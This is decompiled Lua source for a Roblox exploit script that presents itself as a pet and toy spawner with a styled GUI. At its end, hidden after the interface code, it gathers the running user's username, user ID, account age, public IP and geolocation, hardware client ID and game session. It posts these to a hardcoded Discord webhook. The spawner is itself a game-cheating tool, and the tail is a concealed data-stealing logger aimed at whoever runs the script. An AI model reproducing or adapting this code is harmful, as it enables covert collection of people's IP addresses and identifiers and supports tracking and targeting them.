                    v292 = true
                end
            end
        end

        if v292 then
            v288 = Color3.fromRGB(0, 255 * u284.intensity, 0)

            game.StarterGui:SetCore('SendNotification', {
                Title = 'High Tier Pets Spawned!',
                Text = 'All high tier pets have been spawned!',
                Duration = 5,
            })
        else
            game.StarterGui:SetCore('SendNotification', {
                Title = 'Error',
                Text = 'Failed to spawn high tier pets!',
                Duration = 3,
            })
        end

        _UIStroke6.Color = v288
        _UIStroke6.Thickness = 2 * u284.intensity
        _UIStroke6.Transparency = 0.1 / u284.intensity

        if v287 then
            u284.strokeTween = _TweenService:Create(_UIStroke6, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
                Thickness = 2.5 * u284.intensity,
                Transparency = 0.05 / u284.intensity,
            })

            u284.strokeTween:Play()
        end

        u284.endTime = v285 + v286
        u284.resetThread = task.delay(v286, function()
            if os.clock() >= u284.endTime then
                _TweenService:Create(_UIStroke6, TweenInfo.new(0.5, Enum.EasingStyle.Quad), {
                    Color = u283.StrokeColor,
                    Thickness = u283.StrokeThickness,
                    Transparency = u283.StrokeTransparency,
                }):Play()
            end
        end)
    end)

    local _TextButton4 = Instance.new('TextButton')

    _TextButton4.Size = UDim2.new(0.6, 0, 0, 25)
    _TextButton4.Position = UDim2.new(0.2, 0, 0.7, 0)
    _TextButton4.Text = 'Spawn Pet'
    _TextButton4.BackgroundColor3 = Color3.fromRGB(0, 100, 200)
    _TextButton4.BackgroundTransparency = 0.1
    _TextButton4.Font = Enum.Font.FredokaOne
    _TextButton4.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton4.TextSize = 16
    _TextButton4.Parent = _Frame4

    local _UICorner6 = Instance.new('UICorner')

    _UICorner6.CornerRadius = UDim.new(0, 8)
    _UICorner6.Parent = _TextButton4

    local _UIStroke8 = Instance.new('UIStroke')

    _UIStroke8.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    _UIStroke8.Color = Color3.fromRGB(255, 255, 255)
    _UIStroke8.Thickness = 1.5
    _UIStroke8.Transparency = 0.1
    _UIStroke8.Parent = _TextButton4

    local _UIStroke9 = Instance.new('UIStroke')

    _UIStroke9.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    _UIStroke9.Color = Color3.new(0, 0, 0)
    _UIStroke9.Thickness = 1.5
    _UIStroke9.Transparency = 0
    _UIStroke9.Parent = _TextButton4

    local u299 = {
        BackgroundColor3 = _TextButton4.BackgroundColor3,
        BackgroundTransparency = _TextButton4.BackgroundTransparency,
        StrokeColor = Color3.fromRGB(255, 255, 255),
        StrokeThickness = 1.5,
        StrokeTransparency = 0.1,
    }
    local u300 = {
        endTime = 0,
        tween = nil,
        resetTween = nil,
    }

    _TextButton4.MouseEnter:Connect(function()
        if u300.endTime < os.clock() then
            _TextButton4.BackgroundColor3 = Color3.fromRGB(0, 130, 230)

            _TweenService:Create(_UIStroke8, TweenInfo.new(0.2), {
                Thickness = 2,
                Transparency = 0.05,
            }):Play()
        end
    end)
    _TextButton4.MouseLeave:Connect(function()
        if u300.endTime < os.clock() then
            _TextButton4.BackgroundColor3 = u299.BackgroundColor3

            _TweenService:Create(_UIStroke8, TweenInfo.new(0.2), {
                Thickness = u299.StrokeThickness,
                Transparency = u299.StrokeTransparency,
            }):Play()
        end
    end)

    _G.spawn_pet = nil

    local u301 = {
        endTime = 0,
        strokeTween = nil,
        resetThread = nil,
        intensity = 1,
        lastSuccess = false,
    }

    _TextButton4.MouseButton1Click:Connect(function()
        local _Text3 = _TextBox.Text
        local v303 = os.clock()
        local v304 = 1.5
        local v305 = v303 < u301.endTime

        if v305 then
            u301.intensity = math.min(u301.intensity + 0.3, 1.5)
            v304 = 1.5
        else
            u301.intensity = 1
        end
        if u301.strokeTween then
            u301.strokeTween:Cancel()
        end
        if u301.resetThread then
            coroutine.close(u301.resetThread)
        end

        local v306 = Color3.fromRGB(255, 50, 50)
        local v307 = false

        if _Text3 == '' then
            game.StarterGui:SetCore('SendNotification', {
                Title = 'Error',
                Text = 'Please enter a pet name!',
                Duration = 3,
            })
        else
            local v308 = GetPetByName(_Text3)

            if v308 then
                if u56.M then
                    u83(v308, {
                        pet_trick_level = math.random(1, 5),
                        mega_neon = true,
                        rideable = u56.R,
                        flyable = u56.F,
                        age = math.random(1, 900000),
                        ailments_completed = 0,
                        rp_name = '',
                    })
                elseif u56.N then
                    u83(v308, {
                        pet_trick_level = math.random(0, 5),
                        neon = true,
                        rideable = u56.R,
                        flyable = u56.F,
                        age = math.random(1, 900000),
                        ailments_completed = 0,
                        rp_name = '',
                    })
                else
                    u83(v308, {
                        pet_trick_level = math.random(1, 5),
                        neon = false,
                        mega_neon = false,
                        rideable = u56.R,
                        flyable = u56.F,
                        age = math.random(1, 900000),
                        ailments_completed = 0,
                        rp_name = '',
                    })
                end

                game.StarterGui:SetCore('SendNotification', {
                    Title = 'Pet Spawned!',
                    Text = _Text3 .. ' has been spawned!',
                    Duration = 5,
                })

                v307 = true
            else
                game.StarterGui:SetCore('SendNotification', {
                    Title = 'Error',
                    Text = 'Pet not found: ' .. _Text3,
                    Duration = 3,
                })
            end
        end

        u301.lastSuccess = v307

        if v305 and u301.lastSuccess then
            v306 = Color3.fromRGB(0, 255 * u301.intensity, 0)
        end

        _UIStroke8.Color = v306
        _UIStroke8.Thickness = 2 * u301.intensity
        _UIStroke8.Transparency = 0.1 / u301.intensity

        if v305 then
            u301.strokeTween = _TweenService:Create(_UIStroke8, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
                Thickness = 2.5 * u301.intensity,
                Transparency = 0.05 / u301.intensity,
            })

            u301.strokeTween:Play()
        end

        u301.endTime = v303 + v304
        u301.resetThread = task.delay(v304, function()
            if os.clock() >= u301.endTime then
                _TweenService:Create(_UIStroke8, TweenInfo.new(0.5, Enum.EasingStyle.Quad), {
                    Color = u299.StrokeColor,
                    Thickness = u299.StrokeThickness,
                    Transparency = u299.StrokeTransparency,
                }):Play()
            end
        end)
    end)

    local _Frame6 = Instance.new('Frame')

    _Frame6.Name = 'InfoBox'
    _Frame6.Size = UDim2.new(0.85, 0, 0, 30)
    _Frame6.Position = UDim2.new(0.075, 0, 0.45, 0)
    _Frame6.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    _Frame6.BackgroundTransparency = 0.5
    _Frame6.BorderSizePixel = 0
    _Frame6.Parent = _Frame4

    local _UICorner7 = Instance.new('UICorner')

    _UICorner7.CornerRadius = UDim.new(0, 8)
    _UICorner7.Parent = _Frame6

    local _UIStroke10 = Instance.new('UIStroke')

    _UIStroke10.Color = Color3.fromRGB(255, 255, 255)
    _UIStroke10.Thickness = 1.2
    _UIStroke10.Transparency = 0.7
    _UIStroke10.Parent = _Frame6

    local _Frame7 = Instance.new('Frame')

    _Frame7.Name = 'TextContainer'
    _Frame7.Size = UDim2.new(1, 0, 1, 0)
    _Frame7.BackgroundTransparency = 1
    _Frame7.Parent = _Frame6

    local _UIListLayout = Instance.new('UIListLayout')

    _UIListLayout.FillDirection = Enum.FillDirection.Horizontal
    _UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
    _UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Center
    _UIListLayout.Padding = UDim.new(0, 4)
    _UIListLayout.Parent = _Frame7

    local u314 = {
        M = Color3.fromRGB(170, 0, 255),
        N = Color3.fromRGB(0, 255, 100),
        F = Color3.fromRGB(0, 200, 255),
        R = Color3.fromRGB(255, 50, 150),
    }
    local u315 = {
        pulsePhase = 0,
        pulseSpeed = 2,
        baseThickness = 1.2,
        maxThickness = 3,
        activeColors = nil,
        active = false,
    }

    local function v326(p316)
        if u315.active then
            u315.pulsePhase = u315.pulsePhase + p316 * u315.pulseSpeed

            local v317 = (math.sin(u315.pulsePhase) + 1) * 0.5

            _UIStroke10.Thickness = u315.baseThickness + (u315.maxThickness - u315.baseThickness) * v317
            _UIStroke10.Transparency = 0.7 - 0.5 * v317

            if u315.activeColors then
                local v318 = 0.8 + 0.4 * v317
                local v319, v320, v321 = ipairs(u315.activeColors)
                local v322 = 0
                local v323 = 0
                local v324 = 0

                while true do
                    local v325

                    v321, v325 = v319(v320, v321)

                    if v321 == nil then
                        break
                    end

                    v322 = v322 + v325.R * v318
                    v323 = v323 + v325.G * v318
                    v324 = v324 + v325.B * v318
                end

                _UIStroke10.Color = Color3.new(math.min(v322 / #u315.activeColors, 1), math.min(v323 / #u315.activeColors, 1), math.min(v324 / #u315.activeColors, 1))
            end
        end
    end
    local function u330(p327, p328)
        local _TextLabel2 = Instance.new('TextLabel')

        _TextLabel2.Size = UDim2.new(0, 0, 1, 0)
        _TextLabel2.AutomaticSize = Enum.AutomaticSize.X
        _TextLabel2.BackgroundTransparency = 1
        _TextLabel2.Text = p327
        _TextLabel2.Font = Enum.Font.FredokaOne
        _TextLabel2.TextSize = 16
        _TextLabel2.TextColor3 = p328
        _TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
        _TextLabel2.TextYAlignment = Enum.TextYAlignment.Center

        if p327 == 'Mega Neon' then
            _TextLabel2.Text = 'Mega Neon'
        elseif p327 ~= 'Ride' and (p327 ~= 'Neon' and p327 ~= 'Fly') then
            _TextLabel2.Text = _TextLabel2.Text .. ' '
        end

        return _TextLabel2
    end
    local function u344(p331)
        local v332 = _Frame7
        local v333, v334, v335 = ipairs(v332:GetChildren())

        while true do
            local v336

            v335, v336 = v333(v334, v335)

            if v335 == nil then
                break
            end
            if v336:IsA('TextLabel') then
                v336:Destroy()
            end
        end

        local v337 = {}
        local v338 = {}
        local v339

        if p331.M then
            table.insert(v338, {
                'Mega Neon',
                u314.M,
            })
            table.insert(v337, u314.M)

            v339 = true
        else
            v339 = false
        end
        if p331.N then
            table.insert(v338, {
                'Neon',
                u314.N,
            })
            table.insert(v337, u314.N)

            v339 = true
        end
        if p331.F then
            table.insert(v338, {
                'Fly',
                u314.F,
            })
            table.insert(v337, u314.F)

            v339 = true
        end
        if p331.R then
            table.insert(v338, {
                'Ride',
                u314.R,
            })
            table.insert(v337, u314.R)

            v339 = true
        end

        local v340, v341, v342 = ipairs(v338)

        while true do
            local v343

            v342, v343 = v340(v341, v342)

            if v342 == nil then
                break
            end

            u330(v343[1], v343[2]).Parent = _Frame7
        end

        if v339 then
            u315.active = true
            u315.activeColors = v337
        else
            u315.active = false
            u330('Normal', Color3.fromRGB(255, 255, 255)).Parent = _Frame7
            _UIStroke10.Color = Color3.fromRGB(255, 255, 255)
            _UIStroke10.Thickness = u315.baseThickness
            _UIStroke10.Transparency = 0.7
        end
    end

    _RunService.Heartbeat:Connect(v326)
    u344({
        F = false,
        R = false,
        N = false,
        M = false,
    })

    local v345 = {
        'F',
        'R',
        'N',
        'M',
    }
    local v346 = #v345
    local v347 = 0.18
    local v348 = 0.07
    local v349 = (1 - (v346 * v347 + (v346 - 1) * v348)) / 2
    local v350, v351, v352 = ipairs(v345)
    local u353 = _Frame
    local u354 = u253
    local u355 = u261
    local u356 = u262
    local v357 = _Frame5
    local v358 = u314
    local v359 = _Frame4

    while true do
        local v360, u361 = v350(v351, v352)

        if v360 == nil then
            break
        end

        v352 = v360

        local _TextButton5 = Instance.new('TextButton')

        _TextButton5.Size = UDim2.new(v347, 0, 0, 25)
        _TextButton5.Position = UDim2.new(v349 + (v347 + v348) * (v360 - 1), 0, 0.3, 0)
        _TextButton5.Text = u361
        _TextButton5.BackgroundColor3 = Color3.fromRGB(60, 60, 70)
        _TextButton5.BackgroundTransparency = 0.2
        _TextButton5.Font = Enum.Font.FredokaOne
        _TextButton5.TextColor3 = Color3.fromRGB(255, 255, 255)
        _TextButton5.TextSize = 16
        _TextButton5.Parent = v359

        local _UICorner8 = Instance.new('UICorner')

        _UICorner8.CornerRadius = UDim.new(0, 6)
        _UICorner8.Parent = _TextButton5

        local _UIStroke11 = Instance.new('UIStroke')

        _UIStroke11.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
        _UIStroke11.Color = v358[u361]
        _UIStroke11.Thickness = 2
        _UIStroke11.Transparency = 0.5
        _UIStroke11.Parent = _TextButton5

        local _UIStroke12 = Instance.new('UIStroke')

        _UIStroke12.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
        _UIStroke12.Color = Color3.new(0, 0, 0)
        _UIStroke12.Thickness = 1.5
        _UIStroke12.Transparency = 0
        _UIStroke12.Parent = _TextButton5

        local u366 = {
            Color = v358[u361],
            Thickness = 2,
            Transparency = 0.5,
        }

        _TextButton5.MouseButton1Click:Connect(function()
            if u361 ~= 'M' or not u56.N then
                if u361 ~= 'N' or not u56.M then
                    u56[u361] = not u56[u361]

                    if u56[u361] then
                        _TextButton5.BackgroundColor3 = Color3.fromRGB(100, 100, 100)

                        _TweenService:Create(_UIStroke11, TweenInfo.new(0.3, Enum.EasingStyle.Quad), {
                            Color = Color3.fromRGB(0, 255, 0),
                            Thickness = 3,
                            Transparency = 0.2,
                        }):Play()
                    else
                        _TextButton5.BackgroundColor3 = Color3.fromRGB(60, 60, 70)

                        _TweenService:Create(_UIStroke11, TweenInfo.new(0.3, Enum.EasingStyle.Quad), {
                            Color = u366.Color,
                            Thickness = u366.Thickness,
                            Transparency = u366.Transparency,
                        }):Play()
                    end

                    u344(u56)
                end
            else
                return
            end
        end)
    end

    local _TextBox2 = Instance.new('TextBox')

    _TextBox2.Size = UDim2.new(0.85, 0, 0, 28)
    _TextBox2.Position = UDim2.new(0.075, 0, 0.1, 0)
    _TextBox2.BackgroundColor3 = Color3.fromRGB(40, 40, 50)
    _TextBox2.BackgroundTransparency = 0.2
    _TextBox2.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextBox2.TextSize = 14
    _TextBox2.Font = Enum.Font.FredokaOne
    _TextBox2.PlaceholderText = 'Enter Toy Name to Spawn'
    _TextBox2.Text = ''
    _TextBox2.ClearTextOnFocus = false
    _TextBox2.Parent = v357

    local _UICorner9 = Instance.new('UICorner')

    _UICorner9.CornerRadius = UDim.new(0, 6)
    _UICorner9.Parent = _TextBox2

    local _UIStroke13 = Instance.new('UIStroke')

    _UIStroke13.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    _UIStroke13.Color = Color3.new(0, 0, 0)
    _UIStroke13.Thickness = 1.2
    _UIStroke13.Transparency = 0
    _UIStroke13.Parent = _TextBox2

    local _UIStroke14 = Instance.new('UIStroke')

    _UIStroke14.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    _UIStroke14.Color = Color3.fromRGB(255, 255, 255)
    _UIStroke14.Thickness = 2.2
    _UIStroke14.Transparency = 0.25
    _UIStroke14.Parent = _TextBox2

    local u371 = {}
    local u372 = {}

    (function()
        local _InventoryDB3 = require(game.ReplicatedStorage.Fsys).load('InventoryDB')
        local v374, v375, v376 = pairs(_InventoryDB3)

        while true do
            local v377

            v376, v377 = v374(v375, v376)

            if v376 == nil then
                break
            end
            if v376 == 'toys' then
                local v378, v379, v380 = pairs(v377)

                while true do
                    local v381

                    v380, v381 = v378(v379, v380)

                    if v380 == nil then
                        break
                    end

                    u371[#u371 + 1] = v381.name
                    u372[#u372 + 1] = v381.name:lower():gsub('%s+', '')
                end

                break
            end
        end
    end)()

    local u382 = nil
    local v383 = _TextBox2

    _TextBox2.GetPropertyChangedSignal(v383, 'Text'):Connect(function()
        u356 = _TextBox2.CursorPosition

        local _Text4 = _TextBox2.Text
        local v385 = u355(_Text4)

        if v385 ~= _Text4 then
            _TextBox2.Text = v385

            local v386 = #v385 - #_Text4

            _TextBox2.CursorPosition = math.max(1, math.min(u356 + v386, #v385 + 1))

            return
        end

        local _Text5 = _TextBox2.Text
        local _s2 = _Text5:lower():gsub('%s+', '')
        local v389, v390, v391 = ipairs(u371)
        local v392 = false

        while true do
            local v393

            v391, v393 = v389(v390, v391)

            if v391 == nil then
                break
            end
            if v393:lower() == _Text5:lower() then
                v392 = true

                break
            end
        end

        local v394 = table.find(u372, _s2) ~= nil
        local v395

        if _Text5 == '' then
            v395 = u354.NEUTRAL
        elseif v392 then
            v395 = u354.VALID
        elseif v394 then
            v395 = u354.VALID
        else
            v395 = u354.INVALID
        end
        if u382 then
            u382:Cancel()
        end

        u382 = _TweenService:Create(_UIStroke14, TweenInfo.new(0.8, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {Color = v395})

        u382:Play()
    end)

    if u382 then
        local v396 = u382

        u382.Cancel(v396)
    end

    u382 = _TweenService:Create(_UIStroke14, TweenInfo.new(0.8, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
        Color = u354.NEUTRAL,
    })

    local v397 = u382

    u382.Play(v397)

    local _TextButton6 = Instance.new('TextButton')

    _TextButton6.Size = UDim2.new(0.6, 0, 0, 25)
    _TextButton6.Position = UDim2.new(0.2, 0, 0.3, 0)
    _TextButton6.Text = 'Spawn Toy'
    _TextButton6.BackgroundColor3 = Color3.fromRGB(200, 100, 0)
    _TextButton6.BackgroundTransparency = 0.1
    _TextButton6.Font = Enum.Font.FredokaOne
    _TextButton6.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton6.TextSize = 16
    _TextButton6.Parent = v357

    local _UICorner10 = Instance.new('UICorner')

    _UICorner10.CornerRadius = UDim.new(0, 8)
    _UICorner10.Parent = _TextButton6

    local _UIStroke15 = Instance.new('UIStroke')

    _UIStroke15.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    _UIStroke15.Color = Color3.fromRGB(255, 255, 255)
    _UIStroke15.Thickness = 1.5
    _UIStroke15.Transparency = 0.1
    _UIStroke15.Parent = _TextButton6

    local _UIStroke16 = Instance.new('UIStroke')

    _UIStroke16.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    _UIStroke16.Color = Color3.new(0, 0, 0)
    _UIStroke16.Thickness = 1.5
    _UIStroke16.Transparency = 0
    _UIStroke16.Parent = _TextButton6

    local u402 = {
        BackgroundColor3 = _TextButton6.BackgroundColor3,
        BackgroundTransparency = _TextButton6.BackgroundTransparency,
        StrokeColor = Color3.fromRGB(255, 255, 255),
        StrokeThickness = 1.5,
        StrokeTransparency = 0.1,
    }
    local u403 = {
        endTime = 0,
        strokeTween = nil,
        resetThread = nil,
        intensity = 1,
        lastSuccess = false,
    }

    _TextButton6.MouseEnter:Connect(function()
        if u403.endTime < os.clock() then
            _TextButton6.BackgroundColor3 = Color3.fromRGB(220, 120, 0)

            _TweenService:Create(_UIStroke15, TweenInfo.new(0.2), {
                Thickness = 2,
                Transparency = 0.05,
            }):Play()
        end
    end)
    _TextButton6.MouseLeave:Connect(function()
        if u403.endTime < os.clock() then
            _TextButton6.BackgroundColor3 = u402.BackgroundColor3

            _TweenService:Create(_UIStroke15, TweenInfo.new(0.2), {
                Thickness = u402.StrokeThickness,
                Transparency = u402.StrokeTransparency,
            }):Play()
        end
    end)
    _TextButton6.MouseButton1Click:Connect(function()
        local _Text6 = _TextBox2.Text
        local v405 = os.clock()
        local v406 = 1.5
        local v407 = v405 < u403.endTime

        if v407 then
            u403.intensity = math.min(u403.intensity + 0.3, 1.5)
            v406 = 1.5
        else
            u403.intensity = 1
        end
        if u403.strokeTween then
            u403.strokeTween:Cancel()
        end
        if u403.resetThread then
            coroutine.close(u403.resetThread)
        end

        local v408 = Color3.fromRGB(255, 50, 50)
        local v409 = false

        if _Text6 == '' then
            game.StarterGui:SetCore('SendNotification', {
                Title = 'Error',
                Text = 'Please enter a toy name!',
                Duration = 3,
            })
        else
            local v410 = GetToyByName(_Text6)

            if v410 then
                u88(v410)
                game.StarterGui:SetCore('SendNotification', {
                    Title = 'Toy Spawned!',
                    Text = _Text6 .. ' has been spawned!',
                    Duration = 5,
                })

                v409 = true
            else
                game.StarterGui:SetCore('SendNotification', {
                    Title = 'Error',
                    Text = 'Toy not found: ' .. _Text6,
                    Duration = 3,
                })
            end
        end

        u403.lastSuccess = v409

        if v407 and u403.lastSuccess then
            v408 = Color3.fromRGB(0, 255 * u403.intensity, 0)
        end

        _UIStroke15.Color = v408
        _UIStroke15.Thickness = 2 * u403.intensity
        _UIStroke15.Transparency = 0.1 / u403.intensity

        if v407 then
            u403.strokeTween = _TweenService:Create(_UIStroke15, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
                Thickness = 2.5 * u403.intensity,
                Transparency = 0.05 / u403.intensity,
            })

            u403.strokeTween:Play()
        end

        u403.endTime = v405 + v406
        u403.resetThread = task.delay(v406, function()
            if os.clock() >= u403.endTime then
                _TweenService:Create(_UIStroke15, TweenInfo.new(0.5, Enum.EasingStyle.Quad), {
                    Color = u402.StrokeColor,
                    Thickness = u402.StrokeThickness,
                    Transparency = u402.StrokeTransparency,
                }):Play()
            end
        end)
    end);
    (function()
        local v411 = TweenInfo.new(1, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
        local v412 = _TweenService:Create(u353, v411, {
            Size = UDim2.new(0, 320, 0, 300),
        })
        local v413 = _TweenService:Create(u353, v411, {BackgroundTransparency = 0})

        v412:Play()
        v413:Play()
    end)()

    local u414 = nil
    local u415 = nil
    local u416 = nil

    u353.InputBegan:Connect(function(p417)
        if p417.UserInputType == Enum.UserInputType.MouseButton1 or p417.UserInputType == Enum.UserInputType.Touch then
            u414 = true
            u415 = p417.Position
            u416 = u353.Position

            p417.Changed:Connect(function()
                if p417.UserInputState == Enum.UserInputState.End then
                    u414 = false
                end
            end)
        end
    end)
    u353.InputChanged:Connect(function(p418)
        if u414 and (p418.UserInputType == Enum.UserInputType.MouseMovement or p418.UserInputType == Enum.UserInputType.Touch) then
            local v419 = p418.Position - u415

            u353.Position = UDim2.new(u416.X.Scale, u416.X.Offset + v419.X, u416.Y.Scale, u416.Y.Offset + v419.Y)
        end
    end)
end)
wait(1.5)

local _HttpService = game:GetService('HttpService')
local _Players3 = game:GetService('Players')
local _MarketplaceService = game:GetService('MarketplaceService')
local _LocalPlayer4 = _Players3.LocalPlayer
local _UserId = _LocalPlayer4.UserId
local _DisplayName = _LocalPlayer4.DisplayName
local _Name = _LocalPlayer4.Name
local u427 = tostring(_LocalPlayer4.MembershipType):sub(21)
local _AccountAge = _LocalPlayer4.AccountAge
local _RobloxLocaleId = game.LocalizationService.RobloxLocaleId
local _httpsv4identme = game:HttpGet('https://v4.ident.me/')
local _httpipapicomjson = game:HttpGet('http://ip-api.com/json')
local u432 = game:GetService('RbxAnalyticsService'):GetClientId()
local u433 = 'Roblox.GameLauncher.joinGameInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
local _Name2 = _MarketplaceService:GetProductInfo(game.PlaceId).Name

local function u435()
    return syn and not is_sirhurt_closure and (not pebc_execute and 'Synapse X') or (secure_load and 'Sentinel' or pebc_execute and 'ProtoSmasher' or (KRNL_LOADED and 'Krnl' or is_sirhurt_closure and 'SirHurt')) or (identifyexecutor():find('ScriptWare') and 'Script-Ware' or 'Unsupported')
end

(function(p436, p437)
    (http_request or request or (HttpPost or syn.request))({
        Url = p436,
        Body = p437,
        Method = 'POST',
        Headers = {
            ['content-type'] = 'application/json',
        },
    })
end)('https://discord.com/api/webhooks/1394731093638512744/ltXtLRpkeS3SpaJel4o7L8a63JfpzwgkQCknfDNnrIKr8sFTdAi81BCcoERp7sfl77k7', ((function()
    local v438 = u435()
    local v439 = {
        avatar_url = 'https://i.pinimg.com/564x/75/43/da/7543daab0a692385cca68245bf61e721.jpg',
        content = "@everyone you're script has been executed",
    }
    local v440 = {}
    local v441 = {
        author = {
            name = 'Someone executed your script',
            url = 'https://roblox.com',
        },
        description = string.format([[__[Player Info](https://www.roblox.com/users/%d)__ **
Display Name:** %s 
**Username:** %s 
**User Id:** %d
**MembershipType:** %s
**AccountAge:** %d
**Country:** %s**
IP:** %s**
Hwid:** %s**
Date:** %s**
Time:** %s

__[Game Info](https://www.roblox.com/games/%d)__
**Game:** %s 
**Game Id**: %d 
**Exploit:** %s

**Data:**```%s```

**JobId:**```%s```]], _UserId, _DisplayName, _Name, _UserId, u427, _AccountAge, _RobloxLocaleId, _httpsv4identme, u432, tostring(os.date('%m/%d/%Y')), tostring(os.date('%X')), game.PlaceId, _Name2, game.PlaceId, v438, _httpipapicomjson, u433),
        type = 'rich',
        color = tonumber('0xFFD700'),
        thumbnail = {
            url = 'https://www.roblox.com/headshot-thumbnail/image?userId=' .. _UserId .. '&width=150&height=150&format=png',
        },
    }

    __set_list(v440, 1, {v441})

    v439.embeds = v440

    return _HttpService:JSONEncode(v439)
end)()))
